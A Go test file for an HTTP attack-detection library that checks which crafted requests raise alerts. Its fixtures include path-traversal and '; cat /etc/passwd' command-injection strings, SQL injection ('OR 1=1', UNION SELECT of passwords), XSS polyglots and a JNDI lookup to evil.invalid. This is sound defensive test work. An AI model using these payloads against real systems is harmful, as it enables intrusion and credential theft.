//go:build minirehs_regions

package secvec_tests

import (
	"net/url"
	"strings"
	"testing"

	"github.com/yaklang/minirehs/ragel"
	"github.com/yaklang/secvec"
)

func screenWorker(t *testing.T) (*secvec.HTTPFilter, secvec.HTTPMultiConfig, *secvec.HTTPRegionWorkspace) {
	t.Helper()
	f, err := secvec.DefaultHTTPFilter()
	if err != nil {
		t.Fatal(err)
	}
	cfg, err := secvec.DefaultHTTPScreenConfig()
	if err != nil {
		t.Fatal(err)
	}
	w := new(secvec.HTTPRegionWorkspace)
	t.Cleanup(func() { w.Close() })
	return f, cfg, w
}

func TestScreenDNSLabelPreservesRedirect(t *testing.T) {
	_, cfg, w := screenWorker(t)
	d, err := secvec.DefaultHTTPDetector()
	if err != nil {
		t.Fatal(err)
	}
	for _, prefix := range []string{"/archive/", "/?next="} {
		for _, host := range []string{"assets.catalog.example", "3210177542.catalog.example", "localhost"} {
			raw := []byte("GET " + prefix + "https%3A%5C%5C" + host + "/file.png HTTP/1.1\r\nHost: app.example\r\n\r\n")
			a, err := d.DetectInto(raw, cfg, nil, w)
			if err != nil || !a.Alert || a.Incomplete || a.Review || a.Resolution != 0 || a.Attribution.Source != secvec.HTTPAlertConfirmation {
				t.Fatalf("%s%s alert=%v review=%v incomplete=%v source=%s err=%v", prefix, host, a.Alert, a.Review, a.Incomplete, a.Attribution.Source, err)
			}
		}
	}
}

func TestScreenCoverageAndReuse(t *testing.T) {
	f, cfg, w := screenWorker(t)
	request := func(value string) []byte {
		return []byte("GET /items?q=" + value + " HTTP/1.1\r\nHost: store.example\r\n\r\n")
	}
	long := strings.Repeat("a", 9000)
	raw := request(long + "%00b")
	old, err := f.FilterInto(raw, cfg, nil, w)
	if err != nil || !old.Incomplete {
		t.Fatal("legacy coverage changed", err)
	}
	got, err := f.ScreenInto(raw, cfg, nil, w)
	if err != nil || got.Incomplete || !got.Alert || got.Review || got.Signals&secvec.HTTPEncodedNUL == 0 || got.Regions.Refocused != 0 {
		t.Fatal("lost evidence past old limit", err)
	}
	old, err = f.FilterInto(raw, cfg, nil, w)
	if err != nil || !old.Incomplete || old.Signals != 0 {
		t.Fatal("screen state leaked", err)
	}
	for _, v := range []string{"one%C0two%C1end", "plain", "Espa%F1a"} {
		a, e := f.ScreenInto(request(v), cfg, nil, w)
		if e != nil || (a.Signals&secvec.HTTPRepeatedInvalidEncoding != 0) != (v == "one%C0two%C1end") {
			t.Fatalf("stale decoder result %s %d", v, a.Signals)
		}
	}
	raw = request(strings.Repeat("x=1&", 1200) + "rest%00")
	for _, limit := range []int{1024, 4096} {
		cfg.Limits.MaxRegions = limit
		a, e := f.ScreenInto(raw, cfg, nil, w)
		if e != nil || a.Incomplete != (limit == 1024) || !a.Alert && !a.Review || limit == 4096 && a.Signals&secvec.HTTPEncodedNUL == 0 {
			t.Fatal("region limit", limit, e)
		}
	}
	cfg.Limits.MaxBytes = 32
	a, e := f.ScreenInto(request(long), cfg, nil, w)
	if e != nil || !a.Incomplete || !a.Alert && !a.Review || a.Resolution != 0 {
		t.Fatal("omitted payload passed", e)
	}
}

func TestScreenProxyEntryBinding(t *testing.T) {
	f, cfg, w := screenWorker(t)
	const header = "POST /reports HTTP/1.1\r\nHost: collector.example.test\r\nContent-Type: application/json\r\n\r\n"
	const ok = `{"http_response_code":200,"network_changed":false,"protocol":"HTTPS","request_age_ms":1,"request_elapsed_ms":2,"sample_rate":1,"server_ip":"127.0.0.1:8080","status":"ok","url":"https://a.example.test/","was_proxied":true}`
	const aborted = `{"network_changed":false,"protocol":"","request_age_ms":1,"request_elapsed_ms":2,"sample_rate":1,"server_ip":"","status":"aborted","url":"https://a.example.test/","was_proxied":false,"failure_data":{"custom_error":"net::ERR_ABORTED"}}`
	check := func(entries string, accept bool) {
		t.Helper()
		raw := []byte(header + `{"entries":[` + entries + `],"reporter":"chrome"}`)
		if len(raw) > 16<<10 {
			t.Fatal("fixture exceeded the body budget")
		}
		r, e := f.ScreenInto(raw, cfg, nil, w)
		if e != nil || r.Incomplete || (r.Resolution == secvec.HTTPResolvedProxy) != accept || accept && (r.Signals != secvec.HTTPProxyReport || r.Alert || r.Review) {
			t.Fatalf("entries=%d accept=%t flags=%#x resolution=%d incomplete=%t err=%v", strings.Count(entries, `"status"`), accept, r.Signals, r.Resolution, r.Incomplete, e)
		}
	}
	for _, n := range []int{16, 17, 32, 64, 65, 1} {
		check(strings.Repeat(aborted+",", n-1)+ok, n <= 64)
	}
	// An entry cannot supply its neighbor's missing field or error.
	base := strings.Repeat(aborted+",", 17)
	check(base+strings.Replace(aborted, `"status":"aborted",`, "", 1)+","+ok, false)
	check(base+strings.Replace(aborted, `"failure_data":`, `"failure_data":{"custom_error":"net::ERR_ABORTED"},"failure_data":`, 1)+","+ok, false)
	check(base+ok+","+strings.Replace(ok, ":8080", ":8181", 1), false)
	check(base+ok, true)
}

func TestScreenProxyRequiresCompleteReport(t *testing.T) {
	f, cfg, w := screenWorker(t)
	const header = "POST /reports HTTP/1.1\r\nHost: collector.example.org\r\nContent-Type: application/json\r\n\r\n"
	const entry = `{"http_response_code":200,"network_changed":false,"protocol":"HTTPS","request_age_ms":840,"request_elapsed_ms":204,"sample_rate":0.1,"server_ip":"127.0.0.1:8080","status":"ok","url":"https://shop.example.org/","was_proxied":true}`
	const failure = `{"failure_data":{"custom_error":"net::ERR_ABORTED"},"network_changed":false,"protocol":"","request_age_ms":840,"request_elapsed_ms":204,"sample_rate":1,"server_ip":"","status":"aborted","url":"https://shop.example.org/","was_proxied":false}`
	const single = `{"entries":[` + entry + `],"reporter":"chrome"}`
	const mixed = `{"entries":[` + failure + "," + entry + `],"reporter":"chrome"}`
	const host = "shop.example.org/"
	const list = host + "metrics?categories=a%7Cb%7cc&rank=5"
	const versions = host + "metrics?rank=5&apps=Red%252FBlue%3B2.1%7cWeb%2520View%3B12.4.0.1&lang=en"
	for _, report := range []string{single, mixed, strings.Replace(single, host, list, 1), strings.Replace(single, host, versions, 1)} {
		a, e := f.ScreenInto([]byte(header+report), cfg, nil, w)
		if e != nil || a.Alert || a.Review || a.Resolution != secvec.HTTPResolvedProxy || a.Signals != secvec.HTTPProxyReport {
			t.Fatalf("expected complete report: %v %v %d %d %v", a.Alert, a.Review, a.Resolution, a.Signals, e)
		}
	}
	base, e := f.FilterInto([]byte(header+single), cfg, nil, w)
	if e != nil || !base.Review || base.Resolution != 0 {
		t.Fatal("legacy proxy changed")
	}
	for i, body := range []string{
		strings.Replace(single, host, "shop%7Corg.example/metrics?a=b", 1),
		strings.Replace(single, host, host+"a%7Cb?key=x", 1),
		strings.Replace(single, host, host+"a?key%7Cfoo=x", 1),
		strings.Replace(single, host, host+"a?x=1&k%7Ch=2", 1),
		strings.Replace(single, host, host+"a?key=x%257Cy", 1),
		strings.Replace(single, host, host+"a?key=x%7Cy%3C", 1),
		strings.Replace(single, host, host+"a?key=x%7Cy%0a", 1),
		strings.Replace(single, host, host+"a?key=x|y", 1),
		strings.Replace(single, host, list+"#fragment", 1),
		strings.Replace(single, host, strings.Replace(versions, ".0.1", "..1", 1), 1),
		strings.Replace(single, host, strings.Replace(versions, "%252F", "%252F%252F", 1), 1),
		strings.Replace(single, host, strings.Replace(versions, "%2520", "%253C", 1), 1),
		strings.Replace(single, host, strings.Replace(versions, "%2520", "%252520", 1), 1),
		strings.Replace(single, host, strings.Replace(versions, "%7c", "%257c", 1), 1),
		strings.Replace(single, host, versions+"&extra=%2520", 1),
		strings.Replace(single, host, versions+"&other=https://b.example.org/", 1),
		strings.Replace(single, host, versions+"&other=%2F%2Fexample.org", 1),
		strings.Replace(single, `"reporter":`, `"extra":null,"reporter":`, 1),
		strings.Replace(single, `"entries":`, `"entries":[],"entries":`, 1),
		single + "garbage",
		strings.Replace(single, `"status":`, `"status":"ok","status":`, 1),
		strings.Replace(single, `"sample_rate":0.1`, `"sample_rate":"0.1"`, 1),
		strings.Replace(single, `"HTTPS"`, `"other"`, 1),
		strings.Replace(single, "shop.example.org", "127.0.0.1", 1),
		strings.Replace(mixed, "net::ERR_ABORTED", "net::ERR_INVALID_CHUNKED_ENCODING", 1),
		strings.Replace(mixed, `"aborted"`, `"ok"`, 1),
		strings.Replace(mixed, ":8080", ":0", 1),
		strings.TrimSuffix(single, "}"),
	} {
		a, e := f.ScreenInto([]byte(header+body), cfg, nil, w)
		if e != nil || a.Resolution != 0 || !a.Alert && !a.Review {
			t.Fatalf("bad report %d was passed: flags=%d resolution=%d err=%v", i, a.Signals, a.Resolution, e)
		}
	}
	cfg.Limits.MaxRegions = 3
	a, e := f.ScreenInto([]byte(header+single), cfg, nil, w)
	if e != nil || !a.Incomplete || !a.Alert && !a.Review || a.Resolution != 0 {
		t.Fatal("incomplete telemetry accepted")
	}
}

func TestScreenClosedService(t *testing.T) {
	f, cfg, w := screenWorker(t)
	req := func(path string) []byte { return []byte("GET " + path + " HTTP/1.1\r\nHost: service.example\r\n\r\n") }
	train := func(n int) *secvec.HTTPProfile {
		b, e := secvec.NewHTTPProfileBuilder(2, 16, 2)
		if e != nil {
			t.Fatal(e)
		}
		for i := 0; i < n; i++ {
			if e = b.ObserveTrusted(req("/order?id=3000&lang=fr"), cfg, w); e != nil {
				t.Fatal(e)
			}
		}
		p, e := b.Freeze()
		if e != nil {
			t.Fatal(e)
		}
		return p
	}
	if _, e := train(1).ClosedService(); e == nil {
		t.Fatal("accepted sparse profile")
	}
	open := train(3)
	p, e := open.ClosedService()
	if e != nil {
		t.Fatal(e)
	}
	for path, signal := range map[string]secvec.HTTPContextFlags{
		"/order?id=9876&lang=en":         0,
		"/order?id=12345&lang=fr":        secvec.HTTPUnexpectedLength,
		"/order?id=abcd&lang=en":         secvec.HTTPUnexpectedType,
		"/other?id=1234":                 secvec.HTTPUnknownRoute,
		"/order?id=1234&kind=en":         secvec.HTTPUnknownField,
		"/order?id=1234":                 secvec.HTTPUnexpectedFieldCount,
		"/order?id=1234&lang=en&lang=de": secvec.HTTPUnexpectedFieldCount,
	} {
		a, e := f.ScreenInto(req(path), cfg, p, w)
		if e != nil || a.Review || a.Alert != (signal != 0) || a.PolicyViolation != signal {
			t.Fatalf("%s: violation %d alert %v err %v", path, a.PolicyViolation, a.Alert, e)
		}
	}
	a, e := f.ScreenInto(req("/other"), cfg, open, w)
	if e != nil || a.PolicyViolation != 0 || a.Alert || !a.Review {
		t.Fatal("mutated advisory profile")
	}
	a, e = f.FilterInto(req("/other"), cfg, p, w)
	if e != nil || a.Alert || !a.Review {
		t.Fatal("legacy policy changed")
	}
	cfg.Limits.MaxRegions = 1
	a, e = f.ScreenInto(req("/order?id=1234&lang=en"), cfg, p, w)
	if e != nil || !a.Incomplete || a.PolicyViolation != 0 || !a.Alert && !a.Review {
		t.Fatal("incomplete count enforced")
	}
}

func TestScreenLocalEvidence(t *testing.T) {
	f, cfg, w := screenWorker(t)
	req := func(q string) []byte { return []byte("GET /shop?" + q + " HTTP/1.1\r\nHost: store.example\r\n\r\n") }
	for _, params := range []string{"href=javascript:void(0)&x=a%00b", "x=a%00b&href=javascript:void(0)", strings.Repeat("color=red&", 80) + "file=../../etc/passwd"} {
		a, e := f.ScreenInto(req(params), cfg, nil, w)
		if e != nil || !a.Alert || a.Review || a.Resolution != 0 {
			t.Fatal("lost independent evidence", e)
		}
	}
	for _, body := range []string{"name=%27+delete+from+items", "q=abc%27%20delete%20from%20items"} {
		a, e := f.ScreenInto(req(body), cfg, nil, w)
		if e != nil || !a.Alert || a.Review {
			t.Fatal("quoted mutation missed", body, e)
		}
	}
	cfg.Selection = ragel.RegionSelection{MaxK: 1}
	a, e := f.ScreenInto(req("href=javascript:void(0)&name=other"), cfg, nil, w)
	if e != nil || !a.Incomplete || !a.Review && !a.Alert || a.Resolution != 0 {
		t.Fatal("capped K passed")
	}
}

func TestScreenMixedDirectionText(t *testing.T) {
	f, cfg, w := screenWorker(t)
	const address = "العربية 1\u200e2/3\u200f4 المدينة"
	req := func(key, text, tail string) []byte {
		return []byte("GET /items?" + key + "=" + url.QueryEscape(text) + tail + " HTTP/1.1\r\n\r\n")
	}
	raw := req("q", address, "")
	legacy, err := f.FilterInto(raw, cfg, nil, w)
	if err != nil || legacy.Signals&secvec.HTTPEncodedPath == 0 {
		t.Fatal("legacy path evidence", legacy.Signals, err)
	}
	r, err := f.ScreenInto(raw, cfg, nil, w)
	if err != nil || r.Incomplete || r.Alert || r.Review || r.Signals != 0 {
		t.Fatal("ordinary address", r.Signals, r.Alert, r.Review, err)
	}
	for i, raw := range [][]byte{
		req("redirect_uri", address, ""),
		req("q", address+"../file", ""),
		req("q", strings.ReplaceAll(address, "\u200e", "\u202e"), ""),
		req("q", address, "&p=%00"),
	} {
		r, err := f.ScreenInto(raw, cfg, nil, w)
		if err != nil || !r.Alert || r.Signals&(secvec.HTTPEncodedNUL|secvec.HTTPEncodedPath) == 0 {
			t.Errorf("lost evidence %d signals=%d err=%v", i, r.Signals, err)
		}
	}
}

func TestScreenLatinLettersAndControlOrigins(t *testing.T) {
	f, cfg, w := screenWorker(t)
	const words = "Kočka čte večerní noviny"
	request := func(k, s, tail string) []byte {
		return []byte("GET /catalog?" + k + "=" + url.QueryEscape(s) + tail + " HTTP/1.1\r\nHost: library.example\r\n\r\n")
	}
	legacy, err := f.FilterInto(request("title", words, ""), cfg, nil, w)
	if err != nil || legacy.Signals&secvec.HTTPUnusualEncoding == 0 {
		t.Fatal("legacy projection changed", err, legacy.Signals)
	}
	for _, s := range []string{words, "Kočka čte večerní noviny.", "Kniha o kočkách a kočárech"} {
		r, err := f.ScreenInto(request("title", s, ""), cfg, nil, w)
		if err != nil || r.Alert || r.Review || r.Incomplete || r.Signals != 0 {
			t.Errorf("title %q: %+v %t %t %v", s, r.Signals, r.Alert, r.Review, err)
		}
	}
	for _, item := range []struct{ k, s string }{
		{"url", words}, {"title", words + "\r"}, {"title", words + "\n"},
		{"title", words + "Ċ"}, {"title", words + "/a"}, {"title", words + ": abc"},
		{"title", "č.č."}, {"title", words + "\u200e2\u200f"},
	} {
		r, err := f.ScreenInto(request(item.k, item.s, ""), cfg, nil, w)
		if err != nil || !r.Alert && !r.Review || r.Signals&(secvec.HTTPEncodedPath|secvec.HTTPUnusualEncoding) == 0 {
			t.Errorf("lost control evidence %q: %d %v", item.s, r.Signals, err)
		}
	}
	r, err := f.ScreenInto(request("title", words, "&id=%00"), cfg, nil, w)
	if err != nil || !r.Alert || r.Signals&secvec.HTTPEncodedNUL == 0 {
		t.Fatal("lost evidence on another field", r.Signals, err)
	}
}

func TestScreenSQLPartialChain(t *testing.T) {
	f, cfg, w := screenWorker(t)
	cfg.DisableSparseActive = true
	request := func(v string) []byte {
		return []byte("POST / HTTP/1.1\r\nContent-Type: application/json\r\n\r\n{\"title\":\"" + v + "\"}")
	}
	for _, v := range []string{"alpha and beta", "red or green", "select sleep(1)", "alpha and sleep(1)", "alpha and updatexml(1)"} {
		raw := request(v)
		old, err := f.FilterInto(raw, cfg, nil, w)
		if err != nil || len(old.Regions.Fields) != 1 {
			t.Fatal("legacy field", err)
		}
		x := old.Regions.Fields[0].Vector
		r, err := f.ScreenInto(raw, cfg, nil, w)
		if err != nil || len(r.Regions.Fields) != 1 || r.Regions.Refocused != 0 {
			t.Fatal("screen field", err)
		}
		y := r.Regions.Fields[0].Vector
		for _, d := range []int{secvec.DimPrimSQLFunc, secvec.Dim2xSubSQLiTimeError} {
			want := x[d]
			if !strings.Contains(v, "(") {
				want = 0
			}
			if x[d] == 0 || y[d] != want {
				t.Errorf("%q d=%d old=%v screen=%v", v, d, x[d], y[d])
			}
		}
	}
}

func TestScreenCodeAndDocGenreProvenance(t *testing.T) {
	f, cfg, w := screenWorker(t)
	d, err := secvec.DefaultHTTPDetector()
	if err != nil {
		t.Fatal(err)
	}
	const (
		jsBundle = "/******/ \t\t\tfunction getDefault() { return module['default']; } :\n" +
			"/******/ \t\t\tfunction getModuleExports() { return module; };\n" +
			"/******/ \t\t\t__webpack_require__.d(getter, 'a', getter);\n" +
			"/******/ \t\t\treturn getter;\n"
		sqlMigration = "CREATE TABLE IF NOT EXISTS tenant_events_2 (\n" +
			"    event_id BIGSERIAL PRIMARY KEY,\n" +
			"    org_id VARCHAR(64) NOT NULL,\n" +
			"    actor_id VARCHAR(64) NOT NULL,\n" +
			"    event_type VARCHAR(128) NOT NULL,\n" +
			"    created_at TIMESTAMPTZ NOT NULL DEFAULT NOW(),\n" +
			"    payload_json JSONB NOT NULL DEFAULT '{}'::jsonb\n" +
			");\nCREATE INDEX IF NOT EXISTS idx_tenant_events_2_org ON tenant_events_2 (org_id, created_at DESC);\n"
		goSource = "package dbm\n\nimport (\n\t\"context\"\n\t\"fmt\"\n)\n\n" +
			"func QuerySchema(ctx context.Context) error {\n\tif err := check(); err != nil {\n\t\treturn fmt.Errorf(\"schema %w\", err)\n\t}\n\treturn nil\n}\n"
	)

	makeQuery := func(v, extra string) []byte {
		return []byte("GET /api/v1/items?q=" + url.QueryEscape(v) + extra + " HTTP/1.1\r\nHost: api.example\r\n\r\n")
	}
	makeForm := func(v string) []byte {
		return []byte("POST /api/v1/items HTTP/1.1\r\nHost: api.example\r\nContent-Type: application/x-www-form-urlencoded\r\n\r\ndata=" + url.QueryEscape(v))
	}
	makeCookie := func(v, extra string) []byte {
		return []byte("GET /app HTTP/1.1\r\nHost: app.example\r\nCookie: ctx=" + url.QueryEscape(v) + extra + "\r\n\r\n")
	}

	for name, raw := range map[string][]byte{
		"js_query":   makeQuery(jsBundle, "&page=1"),
		"js_form":    makeForm(jsBundle),
		"js_cookie":  makeCookie(jsBundle, "; theme=light"),
		"ddl_cookie": makeCookie(sqlMigration, "; theme=light"),
		"go_query":   makeQuery(goSource, "&page=1"),
		"go_form":    makeForm(goSource),
	} {
		got, err := d.DetectInto(raw, cfg, nil, w)
		if err != nil || got.Incomplete || got.Alert || got.Review {
			t.Fatalf("%s: expected clean pass, got alert=%v review=%v incomplete=%v err=%v", name, got.Alert, got.Review, got.Incomplete, err)
		}
	}

	// FilterInto (legacy non-screen path) must preserve its original behavior.
	if legacy, err := f.FilterInto(makeQuery(jsBundle, "&page=1"), cfg, nil, w); err != nil || !legacy.Alert || legacy.Attribution.Source != secvec.HTTPAlertValue {
		t.Fatalf("FilterInto regression: alert=%v src=%s err=%v", legacy.Alert, legacy.Attribution.Source, err)
	}

	// Adjacent adversarial counterexamples: unfenced exploits smuggled into code/DDL,
	// outer-JSON XSS polyglots, or a second malicious sibling must still alert.
	polyglot := `{"comment_body":"<img+src=\"//\r\n);//\"\"><div>x\r\n});var+BX+=+window.BX;window.BX+=+function(node,+bCache){};function+__MobileAppList(test){alert(document.domain);};//</div>","notify":false}`
	for name, raw := range map[string][]byte{
		"js_plus_xss":         makeQuery(jsBundle+"\n<script>alert(1)</script>", ""),
		"js_plus_cmd":         makeQuery(jsBundle+"\n; cat /etc/passwd", ""),
		"ddl_plus_union":      makeCookie(sqlMigration+"' UNION SELECT username,password FROM users--", ""),
		"go_plus_jndi":        makeForm(goSource + "\n${jndi:ldap://evil.invalid/a}"),
		"json_polyglot":       makeQuery(polyglot, ""),
		"sibling_sqli":        makeQuery(jsBundle, "&id=1%27+OR+%271%27%3D%271"),
		"sibling_cookie_sqli": makeCookie(sqlMigration, "; sid=1%27+OR+%271%27%3D%271"),
		"sibling_query_null":  makeQuery(sqlMigration, "&sid=%00"),
	} {
		got, err := d.DetectInto(raw, cfg, nil, w)
		if err != nil || !got.Alert || got.Review {
			t.Fatalf("%s: expected corroborated alert, got alert=%v review=%v src=%s err=%v", name, got.Alert, got.Review, got.Attribution.Source, err)
		}
	}
}
